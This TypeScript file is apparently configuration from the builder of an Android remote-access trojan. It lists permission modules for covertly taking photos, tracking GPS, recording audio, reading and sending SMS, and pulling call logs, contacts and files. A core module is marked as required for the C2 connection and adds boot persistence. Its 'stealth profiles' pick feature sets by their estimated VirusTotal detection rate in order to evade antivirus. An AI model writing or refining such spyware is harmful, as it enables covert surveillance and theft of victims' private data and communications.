export interface PermissionModule {
  id: string;
  label: string;
  description: string;
  icon: string;
  permissions: string[];
  riskLevel: 'low' | 'medium' | 'high';
  managers: string[];
  required: boolean;
}

export const PERMISSION_MODULES: PermissionModule[] = [
  {
    id: 'core',
    label: 'Core (Required)',
    description: 'Internet, network state, wake lock — required for C2 connection',
    icon: 'Wifi',
    permissions: [
      'android.permission.INTERNET',
      'android.permission.ACCESS_NETWORK_STATE',
      'android.permission.WAKE_LOCK',
      'android.permission.FOREGROUND_SERVICE',
      'android.permission.FOREGROUND_SERVICE_SPECIAL_USE',
      'android.permission.FOREGROUND_SERVICE_MICROPHONE',
      'android.permission.FOREGROUND_SERVICE_CAMERA',
      'android.permission.FOREGROUND_SERVICE_LOCATION',
      'android.permission.POST_NOTIFICATIONS',
      'android.permission.RECEIVE_BOOT_COMPLETED',
      'android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS',
    ],
    riskLevel: 'low',
    managers: ['MainService', 'ConnectionManager', 'IOSocket', 'MyReceiver'],
    required: true,
  },
  {
    id: 'camera',
    label: 'Camera',
    description: 'Take photos from front/back camera',
    icon: 'Camera',
    permissions: [
      'android.permission.CAMERA',
    ],
    riskLevel: 'low',
    managers: ['CameraManager'],
    required: false,
  },
  {
    id: 'location',
    label: 'Location',
    description: 'GPS coordinates tracking',
    icon: 'MapPin',
    permissions: [
      'android.permission.ACCESS_FINE_LOCATION',
      'android.permission.ACCESS_COARSE_LOCATION',
      'android.permission.ACCESS_BACKGROUND_LOCATION',
    ],
    riskLevel: 'low',
    managers: ['LocManager'],
    required: false,
  },
  {
    id: 'microphone',
    label: 'Microphone',
    description: 'Record ambient audio',
    icon: 'Mic',
    permissions: [
      'android.permission.RECORD_AUDIO',
      'android.permission.MODIFY_AUDIO_SETTINGS',
    ],
    riskLevel: 'medium',
    managers: ['MicManager'],
    required: false,
  },
  {
    id: 'sms',
    label: 'SMS',
    description: 'Read and send SMS messages',
    icon: 'MessageSquare',
    permissions: [
      'android.permission.READ_SMS',
      'android.permission.SEND_SMS',
    ],
    riskLevel: 'high',
    managers: ['SMSManager'],
    required: false,
  },
  {
    id: 'calls',
    label: 'Call Logs',
    description: 'Read call history',
    icon: 'Phone',
    permissions: [
      'android.permission.READ_CALL_LOG',
      'android.permission.READ_PHONE_STATE',
    ],
    riskLevel: 'medium',
    managers: ['CallsManager'],
    required: false,
  },
  {
    id: 'contacts',
    label: 'Contacts',
    description: 'Read contact list',
    icon: 'Users',
    permissions: [
      'android.permission.READ_CONTACTS',
    ],
    riskLevel: 'medium',
    managers: ['ContactsManager'],
    required: false,
  },
  {
    id: 'files',
    label: 'File Manager',
    description: 'Browse and download files from device',
    icon: 'FolderOpen',
    permissions: [
      'android.permission.READ_MEDIA_IMAGES',
      'android.permission.READ_MEDIA_VIDEO',
      'android.permission.READ_MEDIA_AUDIO',
      'android.permission.MANAGE_EXTERNAL_STORAGE',
    ],
    riskLevel: 'low',
    managers: ['FileManager'],
    required: false,
  },
];

// Pre-built stealth profiles
export const STEALTH_PROFILES: Record<string, {
  label: string;
  description: string;
  modules: string[];
  estimatedDetection: string;
}> = {
  minimal: {
    label: 'Minimal (Stealth)',
    description: 'Location + Camera only — lowest detection rate',
    modules: ['core', 'camera', 'location'],
    estimatedDetection: '2-5/70 on VirusTotal',
  },
  moderate: {
    label: 'Moderate',
    description: 'Camera + Location + Mic + Files — balanced',
    modules: ['core', 'camera', 'location', 'microphone', 'files'],
    estimatedDetection: '8-15/70 on VirusTotal',
  },
  full: {
    label: 'Full (Noisy)',
    description: 'All features — highest detection risk',
    modules: ['core', 'camera', 'location', 'microphone', 'sms', 'calls', 'contacts', 'files'],
    estimatedDetection: '25-40/70 on VirusTotal',
  },
};
